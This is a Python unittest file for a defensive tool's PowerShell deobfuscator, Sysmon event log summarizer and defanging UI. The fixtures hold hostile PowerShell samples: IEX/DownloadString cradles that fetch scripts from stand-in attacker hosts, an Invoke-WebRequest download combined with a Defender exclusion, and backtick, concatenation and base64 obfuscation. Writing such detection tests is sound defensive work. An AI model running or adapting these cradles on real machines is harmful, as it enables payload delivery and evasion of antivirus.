"""Unit & offscreen UI tests for PAKET 4A: PowerShell Deobfuscation + Optional Sysmon Support."""
from __future__ import annotations

import base64
import json
import os
import unittest

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtWidgets import QApplication

from kalkan_ai.core.i18n import I18nManager
from kalkan_ai.endpoint.event_log_summarizer import WindowsEventLogSummarizer
from kalkan_ai.endpoint.powershell_deobfuscator import (
    MAX_INPUT_BYTES,
    deobfuscate_powershell,
)
from kalkan_ai.endpoint.system_inventory import (
    ALLOWED_READONLY_PS_COMMANDS,
    CollectionStatus,
    CommandResult,
)
from kalkan_ai.ui.desktop.pages.endpoint_page import EndpointPage


def _get_app() -> QApplication:
    app = QApplication.instance()
    if app is None:
        app = QApplication([])
    return app


def _encode_ps_utf16le(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


class TestPowerShellDeobfuscator(unittest.TestCase):
    """Static stdlib-only PowerShell deobfuscation tests."""

    def test_utf16le_encoded_command_decodes_and_flags_iex_downloadstring(self) -> None:
        inner = "IEX (New-Object Net.WebClient).DownloadString('http://evil.xyz/stage.ps1')"
        b64 = _encode_ps_utf16le(inner)
        cmd = f"powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand {b64}"

        res = deobfuscate_powershell(cmd)
        self.assertTrue(res.is_obfuscated)
        self.assertIn("encoded_command", res.techniques)
        self.assertIn("DownloadString", res.decoded_text)
        self.assertIn("Invoke-Expression/IEX", res.indicators)
        self.assertIn("DownloadString", res.indicators)
        self.assertIn("WebClient", res.indicators)
        self.assertIn("-WindowStyle Hidden", res.indicators)
        self.assertIn("ExecutionPolicy Bypass", res.indicators)
        self.assertTrue(res.risk_boost_reason)

    def test_from_base64_string_backtick_and_concat_deobfuscation(self) -> None:
        # 1. FromBase64String (UTF-8)
        inner = "Invoke-WebRequest http://bad.top/a.exe -OutFile C:\\Temp\\a.exe; Add-MpPreference -ExclusionPath C:\\Temp"
        b64_utf8 = base64.b64encode(inner.encode("utf-8")).decode("ascii")
        cmd1 = f"[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{b64_utf8}'))"
        res1 = deobfuscate_powershell(cmd1)
        self.assertTrue(res1.is_obfuscated)
        self.assertIn("from_base64_string", res1.techniques)
        self.assertIn("Invoke-WebRequest", res1.indicators)
        self.assertIn("Add-MpPreference", res1.indicators)

        # 2. Backtick obfuscation (I`E`X + Down`load`String)
        cmd2 = "I`E`X (New-Object Net.Web`Client).Down`load`String('https://c2.club/p')"
        res2 = deobfuscate_powershell(cmd2)
        self.assertTrue(res2.is_obfuscated)
        self.assertIn("backtick_obfuscation", res2.techniques)
        self.assertIn("IEX", res2.decoded_text)
        self.assertIn("DownloadString", res2.decoded_text)
        self.assertIn("Invoke-Expression/IEX", res2.indicators)
        self.assertIn("DownloadString", res2.indicators)

        # 3. Simple quoted string concatenation ('i'+'ex')
        cmd3 = "& ('i'+'e'+'x') (New-Object ('Net.'+'Sockets'+'.TCPClient'))"
        res3 = deobfuscate_powershell(cmd3)
        self.assertTrue(res3.is_obfuscated)
        self.assertIn("string_concat", res3.techniques)
        self.assertIn("Invoke-Expression/IEX", res3.indicators)
        self.assertIn("Net.Sockets", res3.indicators)

    def test_malformed_base64_oversized_input_and_clean_commands_no_false_positives(self) -> None:
        # Malformed Base64
        res_bad = deobfuscate_powershell("powershell -enc @@@NOT_VALID_BASE64!!!")
        self.assertFalse(res_bad.is_obfuscated)

        # Clean PowerShell commands
        for clean_cmd in (
            "Get-Process | Select-Object Name, Id",
            "Get-ChildItem -Path C:\\Windows\\System32 -ErrorAction SilentlyContinue",
            "Get-Service -Name WinDefend | Format-Table Status, Name",
            "",
        ):
            res_clean = deobfuscate_powershell(clean_cmd)
            self.assertFalse(res_clean.is_obfuscated, f"False positive on: {clean_cmd}")
            self.assertEqual(res_clean.indicators, ())

        # Oversized input (> 64 KB) handled safely and fast without raising
        huge = ("Get-Process; " * 8000) + "powershell -enc " + _encode_ps_utf16le("Write-Output 'ok'")
        self.assertGreater(len(huge.encode("utf-8")), MAX_INPUT_BYTES)
        res_huge = deobfuscate_powershell(huge)
        self.assertIsNotNone(res_huge)


class TestSysmonAndEventLogIntegration(unittest.TestCase):
    """Optional Sysmon (Event ID 1/3/22) + PowerShell deobfuscation integration tests."""

    def test_sysmon_allowlisted_command_is_strictly_readonly(self) -> None:
        self.assertIn("eventlog_sysmon_24h", ALLOWED_READONLY_PS_COMMANDS)
        cmd = ALLOWED_READONLY_PS_COMMANDS["eventlog_sysmon_24h"]
        self.assertIn("Microsoft-Windows-Sysmon/Operational", cmd)
        self.assertIn("Id=1,3,22", cmd)
        self.assertNotIn("Clear-EventLog", cmd)
        self.assertNotIn("Remove-Item", cmd)

    def test_sysmon_present_and_ps_deobfuscation_boosts_risk(self) -> None:
        b64 = _encode_ps_utf16le("IEX (New-Object Net.WebClient).DownloadString('https://evil-c2.xyz/loader.ps1')")
        mock_payloads = {
            "eventlog_system_24h": CommandResult(
                status=CollectionStatus.COLLECTED,
                stdout="[]",
            ),
            "eventlog_powershell_24h": CommandResult(
                status=CollectionStatus.COLLECTED,
                stdout=json.dumps([
                    {
                        "TimeCreated": "2026-12-25T20:00:00Z",
                        "Id": 4104,
                        "LevelDisplayName": "Warning",
                        "ProviderName": "Microsoft-Windows-PowerShell",
                        "Message": f"Creating Scriptblock text: powershell -enc {b64}",
                    }
                ]),
            ),
            "eventlog_security_24h": CommandResult(
                status=CollectionStatus.PERMISSION_DENIED,
                stderr="Access is denied",
            ),
            "eventlog_sysmon_24h": CommandResult(
                status=CollectionStatus.COLLECTED,
                stdout=json.dumps([
                    {
                        "TimeCreated": "2026-12-25T20:01:00Z",
                        "Id": 1,
                        "LevelDisplayName": "Information",
                        "ProviderName": "Microsoft-Windows-Sysmon",
                        "Message": f"Process Create: CommandLine: powershell.exe -e {b64}",
                    },
                    {
                        "TimeCreated": "2026-12-25T20:02:00Z",
                        "Id": 3,
                        "LevelDisplayName": "Information",
                        "ProviderName": "Microsoft-Windows-Sysmon",
                        "Message": "Network connection detected: DestinationIp: 185.199.110.42",
                    },
                    {
                        "TimeCreated": "2026-12-25T20:03:00Z",
                        "Id": 22,
                        "LevelDisplayName": "Information",
                        "ProviderName": "Microsoft-Windows-Sysmon",
                        "Message": "Dns query: QueryName: evil-c2.xyz",
                    },
                ]),
            ),
        }

        summarizer = WindowsEventLogSummarizer(
            platform_name="win32",
            ps_runner=lambda cid: mock_payloads[cid],
        )
        report = summarizer.collect_and_summarize()

        self.assertTrue(report.sysmon_available)
        self.assertEqual(report.counts_by_channel.get("Sysmon"), 3)
        self.assertEqual(report.obfuscated_ps_count, 2)
        self.assertEqual(report.total_events, 4)

        ps_events = [e for e in report.events if e.event_id == 4104]
        sysmon_1 = [e for e in report.events if e.channel == "Sysmon" and e.event_id == 1]
        self.assertEqual(len(ps_events), 1)
        self.assertEqual(len(sysmon_1), 1)
        for ev in (ps_events[0], sysmon_1[0]):
            self.assertEqual(ev.severity, "CRITICAL")
            self.assertTrue(ev.high_risk)
            self.assertIn("encoded_command", ev.obfuscation_techniques)
            self.assertIn("DownloadString", ev.decoded_preview)

    def test_sysmon_missing_silently_skipped_without_breaking_other_channels(self) -> None:
        mock_payloads = {
            "eventlog_system_24h": CommandResult(
                status=CollectionStatus.COLLECTED,
                stdout=json.dumps([
                    {
                        "TimeCreated": "2026-12-25T20:00:00Z",
                        "Id": 7045,
                        "LevelDisplayName": "Information",
                        "ProviderName": "Service Control Manager",
                        "Message": "A service was installed: DemoSvc",
                    }
                ]),
            ),
            "eventlog_powershell_24h": CommandResult(status=CollectionStatus.COLLECTED, stdout="[]"),
            "eventlog_security_24h": CommandResult(status=CollectionStatus.COLLECTED, stdout="[]"),
            "eventlog_sysmon_24h": CommandResult(
                status=CollectionStatus.ERROR,
                stderr="No log was found with name Microsoft-Windows-Sysmon/Operational",
            ),
        }

        summarizer = WindowsEventLogSummarizer(
            platform_name="win32",
            ps_runner=lambda cid: mock_payloads[cid],
        )
        report = summarizer.collect_and_summarize()
        self.assertFalse(report.sysmon_available)
        self.assertNotIn("Sysmon", report.counts_by_channel)
        self.assertEqual(report.total_events, 1)
        self.assertEqual(report.warnings, ())

    def test_endpoint_page_renders_sanitized_decoded_preview_and_retranslates(self) -> None:
        _get_app()
        b64 = _encode_ps_utf16le("IEX (New-Object Net.WebClient).DownloadString('https://evil-c2.xyz/run.ps1')")
        mock_payloads = {
            "eventlog_system_24h": CommandResult(status=CollectionStatus.COLLECTED, stdout="[]"),
            "eventlog_powershell_24h": CommandResult(
                status=CollectionStatus.COLLECTED,
                stdout=json.dumps([
                    {
                        "TimeCreated": "2026-12-25T20:00:00Z",
                        "Id": 4104,
                        "LevelDisplayName": "Warning",
                        "ProviderName": "Microsoft-Windows-PowerShell",
                        "Message": f"powershell -enc {b64}",
                    }
                ]),
            ),
            "eventlog_security_24h": CommandResult(status=CollectionStatus.COLLECTED, stdout="[]"),
            "eventlog_sysmon_24h": CommandResult(
                status=CollectionStatus.COLLECTED,
                stdout=json.dumps([
                    {
                        "TimeCreated": "2026-12-25T20:01:00Z",
                        "Id": 22,
                        "LevelDisplayName": "Information",
                        "ProviderName": "Microsoft-Windows-Sysmon",
                        "Message": "Dns query: example.com",
                    }
                ]),
            ),
        }
        report = WindowsEventLogSummarizer(
            platform_name="win32",
            ps_runner=lambda cid: mock_payloads[cid],
        ).collect_and_summarize()

        page = EndpointPage()
        tr_i18n = I18nManager(language="tr")
        page.retranslate_ui(tr_i18n)
        page.show_event_log_report(report)

        self.assertFalse(page.evlog_sysmon_badge.isHidden())
        self.assertIn("Sysmon: 1", page.evlog_sysmon_badge.text())
        self.assertIn("Gizlenmiş PS: 1", page.evlog_obf_badge.text())

        # Verify decoded preview is shown and defanged via sanitize_ui_text in table tooltip/text
        tooltips = [page.evlog_table.item(r, 5).toolTip() for r in range(page.evlog_table.rowCount())]
        joined_tips = "\n".join(tooltips)
        self.assertIn("[Çözülen]", joined_tips)
        self.assertIn("hxxps://evil-c2[.]xyz/run[.]ps1", joined_tips)
        self.assertNotIn("https://evil-c2.xyz", joined_tips)

        # Switch TR -> EN live
        en_i18n = I18nManager(language="en")
        page.retranslate_ui(en_i18n)
        self.assertIn("Obfuscated PS: 1", page.evlog_obf_badge.text())
        tooltips_en = "\n".join(page.evlog_table.item(r, 5).toolTip() for r in range(page.evlog_table.rowCount()))
        self.assertIn("[Decoded]", tooltips_en)
        page.deleteLater()


if __name__ == "__main__":
    unittest.main()
